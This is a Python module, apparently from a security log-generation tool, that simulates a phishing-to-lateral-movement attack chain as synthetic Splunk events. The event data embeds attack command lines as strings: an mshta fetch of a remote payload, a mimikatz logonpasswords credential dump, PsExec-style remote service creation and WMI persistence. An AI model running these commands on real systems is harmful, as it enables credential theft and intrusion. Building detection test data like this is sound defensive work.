"""
Lateral Movement Attack Scenario
==================================
Simulates a complete lateral movement kill chain:

  Phase 1: Initial access via phishing (web proxy logs showing payload download)
  Phase 2: Local reconnaissance commands (net user, ipconfig, arp, etc.)
  Phase 3: Credential dumping (Sysmon lsass memory access, mimikatz-like events)
  Phase 4: Lateral movement (PsExec-style remote service creation, WMI)
  Phase 5: Persistence on new host (service install, scheduled task)

MITRE ATT&CK Techniques:
  T1566.001  Phishing: Spearphishing Attachment
  T1204.002  User Execution: Malicious File
  T1087.002  Account Discovery: Domain Account
  T1003.001  OS Credential Dumping: LSASS Memory
  T1021.002  Remote Services: SMB/Windows Admin Shares
  T1021.006  Remote Services: Windows Remote Management
  T1543.003  Create or Modify System Process: Windows Service
  T1053.005  Scheduled Task/Job: Scheduled Task
"""

import random
from datetime import datetime, timedelta
from typing import Any, Dict, List, Optional

from splunkforge.generators.auth_events import AuthEventGenerator
from splunkforge.generators.endpoint_events import EndpointEventGenerator
from splunkforge.generators.network_events import NetworkEventGenerator
from splunkforge.generators.sysmon_events import SysmonEventGenerator
from splunkforge.generators.web_events import WebEventGenerator
from splunkforge.generators.base_generator import SecurityEvent
from splunkforge.scenarios.scenario_engine import ScenarioResult
from splunkforge.utils import (
    get_logger,
    random_external_ip,
    random_internal_ip,
    random_username,
    random_hostname,
    random_domain,
    now_utc,
    WindowsEventIDs,
)

logger = get_logger("scenarios.lateral_movement")


class LateralMovementScenario:
    """
    Lateral movement attack scenario simulator.

    Models an adversary who gains initial access via phishing, performs
    local recon, dumps credentials from LSASS memory, and then moves
    laterally to additional hosts using those harvested credentials.
    """

    SCENARIO_NAME = "lateral_movement"

    def run(
        self,
        start_time: Optional[datetime] = None,
        target_count: int = 2,
        attacker_ip: Optional[str] = None,
        initial_host: Optional[str] = None,
        initial_user: Optional[str] = None,
        **kwargs: Any,
    ) -> ScenarioResult:
        """
        Execute the lateral movement scenario.

        Args:
            start_time: Scenario start time.
            target_count: Number of hosts to move laterally to.
            attacker_ip: External attacker IP.
            initial_host: First compromised host.
            initial_user: Initial compromised user.

        Returns:
            ScenarioResult with all attack events.
        """
        if start_time is None:
            start_time = now_utc() - timedelta(hours=2)

        atk_ip = attacker_ip or random_external_ip()
        host0 = initial_host or random_hostname(prefix="WKSTN")
        user0 = initial_user or random_username()
        domain = random_domain()

        # Generate a pivot host chain
        pivot_hosts = [random_hostname(prefix="SRV") for _ in range(target_count)]
        pivot_users = [random_username() for _ in range(target_count)]

        auth_gen = AuthEventGenerator()
        ep_gen = EndpointEventGenerator(default_host=host0)
        net_gen = NetworkEventGenerator()
        sysmon_gen = SysmonEventGenerator(default_host=host0)
        web_gen = WebEventGenerator()

        all_events: List[SecurityEvent] = []
        current_time = start_time

        logger.info(
            "[Lateral Movement] Initial host: %s user: %s | Pivot targets: %s",
            host0, user0, pivot_hosts
        )

        # ------------------------------------------------------------------
        # Phase 1: Initial Access via Phishing
        # ------------------------------------------------------------------
        logger.info("[Phase 1] Phishing initial access")

        # Web proxy log showing download of malicious document
        phish_url = f"https://{random_external_ip()}/invoice_q4.docm"
        proxy_event = net_gen.generate_proxy(
            timestamp=current_time,
            src_ip=random_internal_ip(),
            url=phish_url,
            method="GET",
            status_code=200,
            malicious=True,
        )
        proxy_event.data["bytes_out"] = random.randint(500000, 3000000)
        all_events.append(proxy_event)

        current_time += timedelta(seconds=random.uniform(5, 30))

        # Word spawning cmd.exe (macro execution)
        macro_event = sysmon_gen.generate_process_create(
            timestamp=current_time,
            image="cmd.exe",
            parent_image="WINWORD.EXE",
            command_line="cmd.exe /c mshta.exe http://198.51.100.10/payload.hta",
            user=user0,
            host=host0,
            malicious=True,
        )
        macro_event.severity = "critical"
        all_events.append(macro_event)

        current_time += timedelta(seconds=random.uniform(2, 10))

        # Mshta downloading payload
        mshta_event = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="mshta.exe",
            parent_process="cmd.exe",
            command_line=f"mshta.exe http://198.51.100.{random.randint(1,254)}/payload.hta",
            user=user0,
            host=host0,
            malicious=True,
        )
        mshta_event.severity = "critical"
        all_events.append(mshta_event)

        current_time += timedelta(seconds=random.uniform(5, 20))

        # ------------------------------------------------------------------
        # Phase 2: Local Reconnaissance
        # ------------------------------------------------------------------
        logger.info("[Phase 2] Local reconnaissance")
        recon_events = ep_gen.generate_post_exploitation_sequence(
            host=host0,
            user=user0,
            start_time=current_time,
        )
        all_events.extend(recon_events)
        current_time += timedelta(minutes=random.uniform(3, 10))

        # WMI/LDAP domain recon
        domain_recon = ep_gen.generate_process_create(
            timestamp=current_time,
            process_name="net.exe",
            command_line="net group 'Domain Admins' /domain",
            user=user0,
            host=host0,
            malicious=True,
        )
        all_events.append(domain_recon)
        current_time += timedelta(seconds=random.uniform(10, 30))

        # PowerShell LDAP query
        ldap_event = ep_gen.generate_powershell(
            timestamp=current_time,
            script_block="Get-ADUser -Filter * -Properties SamAccountName,MemberOf | Export-Csv -Path C:\\Temp\\users.csv",
            malicious=True,
        )
        all_events.append(ldap_event)
        current_time += timedelta(minutes=random.uniform(1, 3))

        # ------------------------------------------------------------------
        # Phase 3: Credential Dumping
        # ------------------------------------------------------------------
        logger.info("[Phase 3] Credential dumping from LSASS")

        # Sysmon process access to lsass.exe (mimikatz-style)
        lsass_access = sysmon_gen.generate_process_access(
            timestamp=current_time,
            target_process="C:\\Windows\\System32\\lsass.exe",
            malicious=True,
        )
        lsass_access.severity = "critical"
        all_events.append(lsass_access)

        current_time += timedelta(seconds=random.uniform(1, 5))

        # Optional: mimikatz process creation
        mimikatz_event = sysmon_gen.generate_process_create(
            timestamp=current_time,
            image="C:\\Temp\\m.exe",
            parent_image="C:\\Windows\\System32\\cmd.exe",
            command_line='C:\\Temp\\m.exe "sekurlsa::logonpasswords" "exit"',
            user=user0,
            host=host0,
            malicious=True,
        )
        mimikatz_event.severity = "critical"
        all_events.append(mimikatz_event)
        current_time += timedelta(minutes=random.uniform(1, 3))

        # ------------------------------------------------------------------
        # Phase 4: Lateral Movement
        # ------------------------------------------------------------------
        logger.info("[Phase 4] Lateral movement to %d hosts", len(pivot_hosts))

        for i, (phost, puser) in enumerate(zip(pivot_hosts, pivot_users)):
            logger.info("  Moving to pivot host: %s", phost)

            current_time += timedelta(minutes=random.uniform(2, 8))

            # SMB connection to target host
            smb_event = net_gen.generate_firewall(
                timestamp=current_time,
                src_ip=random_internal_ip(),
                dst_ip=random_internal_ip(),
                dst_port=445,
                action="allow",
                protocol="TCP",
                malicious=True,
            )
            all_events.append(smb_event)

            current_time += timedelta(seconds=random.uniform(2, 10))

            # PsExec-style: sc.exe remote service creation
            psexec_svc = ep_gen.generate_process_create(
                timestamp=current_time,
                process_name="cmd.exe",
                command_line=f'cmd.exe /c sc \\\\{phost} create PSEXESVC binpath= C:\\Windows\\PSEXESVC.exe',
                user=user0,
                host=host0,
                malicious=True,
            )
            all_events.append(psexec_svc)

            current_time += timedelta(seconds=random.uniform(3, 10))

            # Logon event on pivot host (lateral movement logon type 3)
            lateral_logon = auth_gen.generate_event(
                timestamp=current_time,
                event_id=WindowsEventIDs.LOGON_SUCCESS,
                src_ip=random_internal_ip(),
                target_user=puser,
                logon_type=3,
                malicious=True,
            )
            lateral_logon.data["ComputerName"] = phost
            lateral_logon.host = phost
            lateral_logon.severity = "high"
            all_events.append(lateral_logon)

            current_time += timedelta(seconds=random.uniform(5, 20))

            # Discovery on pivot host
            pivot_discovery = ep_gen.generate_process_create(
                timestamp=current_time,
                process_name="cmd.exe",
                command_line="cmd.exe /c whoami && net user /domain && ipconfig /all",
                user=puser,
                host=phost,
                malicious=True,
            )
            all_events.append(pivot_discovery)

        # ------------------------------------------------------------------
        # Phase 5: Persistence on Pivot Host
        # ------------------------------------------------------------------
        logger.info("[Phase 5] Installing persistence on pivot host")
        current_time += timedelta(minutes=random.uniform(2, 5))

        final_host = pivot_hosts[-1]
        final_user = pivot_users[-1]

        # New service for persistence
        svc_persistence = ep_gen.generate_service_install(
            timestamp=current_time,
            service_name="WinMonitor",
            service_path=r"C:\Windows\Temp\winmon.exe",
            malicious=True,
        )
        svc_persistence.data["ComputerName"] = final_host
        svc_persistence.host = final_host
        svc_persistence.severity = "critical"
        all_events.append(svc_persistence)

        current_time += timedelta(seconds=random.uniform(30, 90))

        # WMI persistence subscription
        wmi_event = ep_gen.generate_powershell(
            timestamp=current_time,
            script_block=(
                "$filter = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter "
                "-Arguments @{Name='PersistenceFilter'; EventNamespace='root\\cimv2'; "
                "QueryLanguage='WQL'; Query=\"SELECT * FROM __InstanceModificationEvent "
                "WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime'\"}"
            ),
            malicious=True,
        )
        all_events.append(wmi_event)

        all_events.sort(key=lambda e: e.timestamp)

        metadata = {
            "attacker_ip": atk_ip,
            "initial_host": host0,
            "initial_user": user0,
            "pivot_hosts": pivot_hosts,
            "pivot_users": pivot_users,
            "phases": [
                "initial_access", "local_recon",
                "credential_dumping", "lateral_movement", "persistence"
            ],
            "mitre_techniques": [
                "T1566.001", "T1204.002", "T1087.002",
                "T1003.001", "T1021.002", "T1543.003", "T1053.005",
            ],
        }

        return ScenarioResult(
            scenario_name=self.SCENARIO_NAME,
            attack_events=all_events,
            benign_events=[],
            metadata=metadata,
            start_time=start_time,
            end_time=all_events[-1].timestamp,
        )
